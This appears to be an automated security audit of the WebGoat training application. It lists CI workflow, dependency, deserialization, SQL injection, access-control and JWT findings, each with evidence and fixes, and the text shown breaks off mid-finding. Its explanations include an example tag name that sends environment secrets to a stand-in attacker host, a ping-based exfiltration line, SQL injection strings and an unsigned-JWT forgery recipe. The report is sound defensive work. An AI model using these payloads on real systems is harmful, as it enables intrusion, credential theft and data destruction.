
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-829 (Inclusion of Untrusted Functionality) / supply-chain
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
...
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All third-party actions are referenced by mutable version tags rather than full 40-character commit SHAs. If any of these repositories (especially third-party ones like `pre-commit/action` and `pre-commit-ci/lite-action`) is compromised or a tag is force-moved, an attacker-controlled action version would execute in this workflow on every push/PR build. Since this workflow runs on `pull_request` from forked repositories, a malicious action version could tamper with build artifacts or attempt to exfiltrate any tokens available to the job (GITHUB_TOKEN is read-only by default for `pull_request`, which limits but does not eliminate the impact). Mitigation: pin each action to a specific commit SHA.

## .github/workflows/release.yml

### [HIGH] Shell script injection via `github.ref_name` in workflow `run` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-94 (Improper Control of Generation of Code / GitHub Actions script injection)
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `${{ github.ref_name }}` is expanded verbatim into the `bash` script before execution. The workflow triggers on `push: tags: v*`, and tag names are attacker-influenced data (any principal with write access to the repo can push a tag whose name matches `v*` but contains shell metacharacters, e.g. `v1"; curl -d "$(env)" https://evil.sh; #`). The injected commands execute in the context of the job, which holds `contents: write` on the repository and receives `secrets.DOCKERHUB_USERNAME`/`secrets.DOCKERHUB_TOKEN` (lines 57–58), allowing exfiltration of the Docker Hub credentials, tampering with the release artifacts, or pushing malicious code to `main` in the follow-up job. The same tainted value is re-interpolated into a shell command at line 30 (`mvn ... -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`). Mitigation: pass the value through an environment variable (`env: REF_NAME: ${{ github.ref_name }}`) and reference it as `"$REF_NAME"` in the script, and validate the tag format (e.g. `v[0-9]+...`) before use.

### [MEDIUM] Third-party actions invoked via mutable version tags with a privileged GITHUB_TOKEN
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Filename/Resource — supply-chain: unpinned action reference)
- **Evidence**:
```yaml
      - name: Push the changes to new branch
        uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: `devops-infra/action-commit-push@v1.5.0` and `devops-infra/action-pull-request@v1.4.0` (line 121) are third-party community actions referenced by a mutable tag rather than a full-length commit SHA. If the upstream repository or tag is compromised, the injected code runs with a `GITHUB_TOKEN` granted `contents: write` and `pull-requests: write` (lines 90–92), enabling arbitrary commits to protected branches, malicious PRs, or tampering with the release pipeline. The same mutable-tag pattern applies to `softprops/action-gh-release@v3` (line 37), which runs in a job that publishes artifacts. Pin all third-party actions to a full 40-character commit SHA.

### [LOW] Broad token permissions on the release job
- **File**: `.github/workflows/release.yml:11-12`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```yaml
    permissions:
        contents: write
```
- **Explanation**: The `release` job is granted top-level `contents: write` although its only token usage is creating a draft release (line 44). Combined with the script-injection issue above, this grants injected code write access to the repository. Scope the token with `permissions: contents: write` at minimum per-step where supported, or use a fine-grained/release-scoped token, and ensure the `release` environment requires manual reviewer approval so that tag pushes by non-maintainers cannot trigger privileged steps unattended.

## Dockerfile

### [LOW] Container base image not pinned by digest
- **File**: `Dockerfile:2`
- **CWE**: CWE-1357 (Reliance on Uncontrolled/Externally Defined Data in Supply Chain / mutable tag reference)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced by a mutable tag rather than an immutable digest (`@sha256:...`). A compromise of the upstream repository or a re-tagging of `25-jdk-noble` would cause subsequent builds to silently pull attacker-controlled or different code, enabling a supply-chain attack on the build pipeline. Pinning the image digest (e.g., `eclipse-temurin:25-jdk-noble@sha256:<digest>`) and verifying it with a tool like `cosign`/`docker build --pull` plus image scanning mitigates this.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 with known remote code execution vulnerabilities
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
 112      <xstream.version>1.4.5</xstream.version>
```
and declared as a compile-scope dependency:
```
 146        <dependency>
 147          <groupId>com.thoughtworks.xstream</groupId>
 148          <artifactId>xstream</artifactId>
 149          <version>${xstream.version}</version>
 150        </dependency>
```
- **Explanation**: XStream 1.4.5 predates the large security overhaul in XStream 1.4.16/1.4.17 and is affected by numerous critical CVEs, including CVE-2021-21344, CVE-2021-21345, CVE-2021-29505 and CVE-2020-26258/CVE-2020-26259, which allow remote code execution, server-side request forgery, and arbitrary file deletion when XStream unmarshals attacker-controlled XML. Any endpoint or lesson that feeds user-supplied XML into XStream (a common pattern in this codebase's XML-related lessons) gives an attacker a direct path to RCE on the host running WebGoat. The library should be upgraded to at least 1.4.20 (with the default security framework enabled) or the vulnerable version must be strictly confined to the isolated lesson that requires it, with the default deny-list/security framework active at runtime.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Unsafe deserialization leading to OS command execution in `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data), with resulting CWE-78 (OS Command Injection)
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
      BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
      String line = null;
      while ((line = in.readLine()) != null) {
        log.info(line);
      }
    } catch (IOException e) {
      log.error("IO Exception", e);
    }
  }
}
```
- **Explanation**: The class performs work in `readObject()` based on attacker-controlled serialized fields. Any endpoint that deserializes a `VulnerableTaskHolder` from untrusted input (the class is `Serializable` and the comment says it is used to unserialize "received" objects) allows an attacker to craft a serialized payload whose `taskAction` is executed as an OS command via `Runtime.getRuntime().exec()`. The only mitigations are the prefix check (`sleep`/`ping`) and the 22-character length limit, which still permit meaningful exploitation: an attacker can run e.g. `ping -c1 attacker.com` (or `ping -n 1 attacker.com` on Windows) to establish network reachability/exfiltrate data via DNS or ICMP, or use `sleep <n>` to create measurable timing side channels (blind detection of the deserialization endpoint). Additionally, the timestamp check at lines 54-60 is trivially bypassed since the attacker controls `requestedExecutionTime` in the serialized stream — they simply set it to `LocalDateTime.now()` when generating the payload. Impact: remote command execution on the server for any application that deserializes this class from user-supplied data. Fix: remove command execution from `readObject()` entirely (deserialization should not have side effects), and prefer safe serialization formats (JSON) over native Java serialization for untrusted data.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 (Unprotected Storage of Credentials) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are matched as raw strings, which means they are persisted to the user store in cleartext. Anyone who obtains read access to the database (SQL injection elsewhere, backup leak, SSRF into the DB) recovers every user's password directly. Since users commonly reuse passwords, this also exposes credentials on other systems. A bcrypt/argon2 `PasswordEncoder` must be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled site-wide, any external website can forge state-changing requests on behalf of an authenticated user (form login, lesson submissions, and all `/service/**` endpoints are affected). An attacker only needs the victim to visit a malicious page while logged into WebGoat; the browser will attach the `JSESSIONID` cookie and the request will succeed. Impact includes account modification, password change, and executing lessons/actions as the victim.

### [HIGH] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
                        "/actuator/**")
                    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is `permitAll()`. Depending on the actuator configuration, this exposes `/actuator/env` (configuration values, potential secrets), `/actuator/heapdump` (memory dump containing session tokens/credentials), `/actuator/beans`, `/actuator/mappings`, etc. If `spring-boot-actuator`'s more dangerous endpoints (e.g., env post, restart) are enabled, an unauthenticated attacker can even modify application state. Actuator access should be restricted to an authenticated admin role or a separate management port on an internal interface.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes Spring Security's defaults: `X-Frame-Options`/`frame-ancestors` (clickjacking), `X-Content-Type-Options: nosniff` (MIME sniffing → stored XSS via uploaded content), `Cache-Control` (sensitive pages cached on shared machines), and the Referrer/CSP policies. Combined with the disabled CSRF protection, clickjacking and cached authenticated responses become trivially exploitable against logged-in users.

### [MEDIUM] Unauthenticated POST endpoint allows spoofing mail into any user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
                    .requestMatchers(HttpMethod.POST, "/mail")
                    .permitAll()
```
- **Explanation**: `POST /mail` is fully unauthenticated while `GET /mail` requires a session. Any anonymous attacker who can reach the server can submit mail messages into other users' mailboxes (the recipient is presumably supplied in the POST body, since no authentication context exists). This enables phishing of logged-in users within the application — an attacker injects a convincing message that appears in the victim's authenticated mailbox view. Unless the receiving endpoint strictly validates the recipient against an out-of-band secret, this is an exploitable spoofing primitive.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [MEDIUM] Broken access control: any user can inject spoofed emails into other users' mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-915 (Mass Assignment)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The `Email` object is deserialized directly from the request body and persisted without any validation of the `recipient` (or `sender`) fields and without any check that the caller is authorized to send mail. Any user (or anonymous caller, given the "anonymous" fallback used elsewhere in this controller) can POST a crafted `Email` with an arbitrary `recipient`, injecting a fully attacker-controlled email into another user's mailbox with a spoofed `sender` and `contents`. Since the mailbox is used by lessons to deliver security-sensitive content (e.g., password-reset links, tokens), an attacker can forge such messages to impersonate the system or other users and phish victims through the trusted mailbox UI.

### [MEDIUM] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-285 (Improper Authorization) / CWE-639
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint performs `deleteAll()` on the shared repository with no authentication/authorization check and no scoping to the caller's mailbox. Any user who can reach `DELETE /mail` wipes the mailboxes of every user in the system. This is a multi-tenant data-destruction and denial-of-service issue: lesson emails needed by other users (including emails containing lesson tokens or reset links) are irrecoverably removed, breaking the integrity and availability of the mailbox feature for all users.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username concatenation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A user can register (or trigger `addUser`) with a crafted username such as `foo" authorization dba; DROP SCHEMA x;--` to break out of the quoted identifier and execute arbitrary SQL against the database. Since `addUser` is the registration path, an unauthenticated attacker controls this value, leading to full database compromise (data exfiltration/destruction), depending on the DB user's privileges. The username should be validated against a strict allowlist (or the identifier safely quoted/parameterized where the driver supports it) before being used in DDL.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256
- **Evidence**:
```java
  * the new (plain-text) password – stored as-is because WebGoat uses
  * {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The new password is persisted verbatim in the database with no hashing. Any database read (SQL injection elsewhere, backup leak, log/debug exposure of the user table) reveals every user's cleartext credential, which is especially damaging if credentials are reused. Passwords must be hashed with a strong adaptive hash (e.g., BCrypt/Argon2 via `DelegatingPasswordEncoder`) before storage.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security question verification bypass via attacker-controlled parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification logic only rejects the request when the expected keys are present *and* the answers are wrong. The attacker fully controls the submitted map (it comes from request parameters), so they can submit a map of size 2 containing any keys other than `secQuestion0`/`secQuestion1` (e.g., `foo=x&bar=y`). Both `containsKey` checks evaluate to `false`, both guards are skipped, and `verifyAccount` returns `true` without any correct answer being supplied. The size check at line 59 is the only constraint and is trivially satisfied. This allows an attacker to pass the account-verification step (e.g., to reset or take over the account) without knowing the security answers.

### [HIGH] Broken access control — userId parameter never validated against the account being verified
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
```
- **Explanation**: The `userId` argument, which identifies the account whose security questions are being verified, is never used in the method body. The answers are always checked against the hardcoded `verifyUserId` (1223445) store entry, so verification for *any* user ID is evaluated against the same fixed set of answers. An attacker targeting a different account is not actually challenged with that account's questions, and any IDOR-style caller can invoke verification for arbitrary user IDs with the same predictable answer set. The authorization decision is decoupled from the resource being accessed, allowing verification of accounts the caller does not own.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query allows authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the query is built by string concatenation of user-controlled input (`password_login`) instead of parameterized placeholders (`?`), so the prepared statement provides no protection. The `username_login` check is done separately in Java (`!"Larry".equals(username_login)`), but the password is never validated outside the query. An attacker simply submits `username_login=Larry` and `password_login=' OR '1'='1` (or `' OR 1=1 --`), producing:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`

  The `OR '1'='1'` condition makes the WHERE clause true, `resultSet.next()` returns a row, and the attacker is authenticated as Larry and receives the challenge flag (`flags.getFlag(5)`) in the response. Impact: complete authentication bypass for this endpoint and disclosure of the secret flag. Depending on the database (e.g., HSQLDB/MySQL in WebGoat), stacked queries or UNION-based injection could enable further data exfiltration from the database.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent selection in key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};

...
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: `generateKeyPair()` randomly picks the RSA public exponent from a set that includes critically small values (e = 3, 5, 17, 257) instead of consistently using the recommended e = 65537. Keys generated with e = 3 (or other very small exponents) are significantly weaker: they enable low-public-exponent attacks such as Bleichenbacher-style RSA signature forgery against verifiers that do not strictly enforce PKCS#1 v1.5 padding, Coppersmith-type attacks when padding is predictable or message entropy is low, and broadcast-style recoveries when the same message is processed under multiple keys. Any signature or ciphertext produced with keys from this generator inherits this reduced security margin. Because the exponent is chosen randomly, callers cannot know which strength they received. The generator should be fixed to always use e = 65537 (the commented-out `keyPairGenerator.initialize(2048)` on line 44, which uses the provider default of 65537, was in fact the safer option).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of weak, unsalted MD5 hash exposing secrets to offline cracking
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327 (also CWE-916 – unsalted password hash)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a secret drawn from a small hardcoded dictionary (`SECRETS`) and returns the hex digest directly to the client (`/crypto/hashing/md5`). MD5 is cryptographically broken and unsalted, so anyone who obtains the hash can trivially recover the plaintext via rainbow tables or a dictionary attack over the 5 known values. The same weakness applies to the SHA-256 path (line 56), which hashes unsalted dictionary secrets; while SHA-256 is stronger, the combination of a tiny hardcoded secret space plus an unsalted fast hash handed to the user means the "secret" provides no real protection. Any attacker who can reach these endpoints can enumerate the precomputed digests of `secret`, `admin`, `password`, `123456`, `passw0rd` and immediately determine which secret is in the session, defeating the intended protection and enabling the session-bound answer check at line 74 to be satisfied.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Deserialization of User-Controlled Data Leading to Remote Code Execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint deserializes an attacker-supplied, base64-encoded Java object directly with `ObjectInputStream.readObject()` without any type allow-listing (e.g., no `ObjectInputFilter`/`resolveClass` validation). The `instanceof VulnerableTaskHolder` check at line 46 occurs *after* deserialization, so it provides no protection: any malicious payload is fully executed during `readObject()` itself. The imported gadget class `org.dummy.insecure.framework.VulnerableTaskHolder` executes an arbitrary OS command inside its `readObject()` method, so an attacker can craft a serialized `VulnerableTaskHolder` (or any other gadget available on the classpath) that achieves arbitrary remote code execution on the server by simply POSTing a crafted `token` to `/InsecureDeserialization/task`. The delay-based checks (3000–7000 ms) only gate the lesson's success flag and do not mitigate command execution, which happens before they are evaluated.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers (session hijacking)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29-30`
- **CWE**: CWE-344 (Use of Invariant Value in a Security Context) / CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically incrementing static counter concatenated with the current epoch timestamp (`<counter>-<epochMillis>`). Neither component is secret: an attacker who observes one or two of their own session IDs can trivially derive the counter value and simply guess adjacent counter values (or brute-force a small range around `Instant.now()` for the timestamp portion) to predict other users' session IDs. Since `authenticate()` (lines 40-44) treats any ID already present in the `sessions` queue as fully authenticated, an attacker can inject a guessed ID and take over another user's session. Session tokens must be generated with a CSPRNG (e.g., `SecureRandom` / `UUID.randomUUID()`), not a sequential counter.

### [MEDIUM] Use of non-cryptographic `java.util.Random` for security-sensitive seed
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: The base value of the session-ID counter is seeded with `java.util.Random`, which is not cryptographically secure and, given the JVM startup time window, has a highly restricted entropy space. An attacker can brute-force the small set of possible seeds offline, reconstruct the exact session-ID sequence, and then replay predicted IDs against the `authenticate()` endpoint to hijack sessions. Security-relevant identifiers must be derived from a `SecureRandom` source.

### [MEDIUM] Probabilistic authentication bypass via auto-login
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: Any request that does not present a valid session ID can be silently converted into an authenticated session with 25% probability (whenever the random double is ≥ 0.75), without any credential check. An attacker can simply send repeated unauthenticated requests until one returns `authenticated=true`, gaining a valid session with no credentials at all. Authentication decisions must never depend on randomness; unauthenticated requests must be rejected and require explicit login.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing authorization on profile modification (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285 (Improper Authorization)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `PUT /IDOR/profile/{userId}` endpoint accepts an attacker-supplied `userId` path parameter and a JSON body containing `color` and `role`, then modifies and persists the profile without ever verifying that `userId` corresponds to the authenticated user (`authUserId` is only used to decide which success/failure message to return, never to deny the request). Any authenticated user can enumerate or guess another user's ID and update that user's profile — including changing the `role` field to a lower-privileged value (e.g., role ≤ 1), which is exactly what the success condition at lines 59–60 rewards. The impact is horizontal privilege escalation: an attacker can tamper with other users' profile data and, since the role attribute is attacker-controlled and persisted in session state, potentially influence downstream authorization decisions. The fix is to enforce a server-side authorization check that the `userId` in the URL matches the authenticated principal (or that the caller has an explicit role permitting the modification) before applying the update.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference / Broken Access Control – arbitrary user profile disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint `/IDOR/profile/{userId}` takes a user-supplied `userId` path variable and returns the corresponding `UserProfile` without performing any horizontal (object-level) authorization check that the authenticated session user owns or is permitted to view that profile. The only check is that the requested `userId` differs from the session's own `authUserId` — the inverse of an access control check. The code comment itself acknowledges the missing control ("secure code would ensure there was a horizontal access control check prior to dishing up the requested profile"). An authenticated attacker who knows or enumerates another user's identifier (e.g., sequential IDs such as `2342388`) simply issues `GET /IDOR/profile/2342388` and receives that user's full profile data (name, account details, etc.) in the response output, enabling horizontal privilege escalation and personal-data disclosure. The fix is to verify, server-side and per request, that the session user is authorized to access the requested profile object before returning it.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded authentication password and JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 JWT signing secret are hardcoded in source code. Anyone with access to the source (or a decompiled artifact, or a public repo — this is an OWASP project) can authenticate as "Jerry" via `/JWT/refresh/login` and, more importantly, use `JWT_PASSWORD` to forge arbitrary signed JWTs (e.g., `{"admin":"true","user":"Tom"}`) that will be accepted by `checkout` and `newToken`, resulting in full authentication bypass and privilege escalation.

### [HIGH] JWT parser accepts unsigned `alg: none` tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91-98`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
```
- **Explanation**: The parser (jjwt 0.9.x) accepts tokens with the `alg: none` header even though a signing key was configured, and the code explicitly treats such tokens as valid (the `none` case is a success path). An attacker can craft a token `base64(header {"alg":"none"}).base64({"admin":"true","user":"Tom"}).` with no signature and send it as the `Authorization` header to `/JWT/refresh/checkout`. The claims are trusted without any signature verification, yielding complete authentication/authorization bypass and impersonation of arbitrary users.

### [MEDIUM] Expired JWTs are trusted and refresh tokens are not bound to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-133`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}

if (user == null || refreshToken == null) {
  return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: When the presented access token is expired, the exception is caught and the user is still extracted from the expired token's claims. The refresh token is then validated against a global list with no binding between the refresh token and the user/token it was issued for. An attacker who obtains (or is shown, e.g., via Jerry's login response) any valid refresh token can pair it with an arbitrary — even long-expired — token for another user (e.g., "Tom") and receive freshly minted, valid access and refresh tokens for that user. This defeats token expiration entirely and enables cross-user session fixation/impersonation.

### [MEDIUM] Access tokens never expire and are issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```java
String token =
    Jwts.builder()
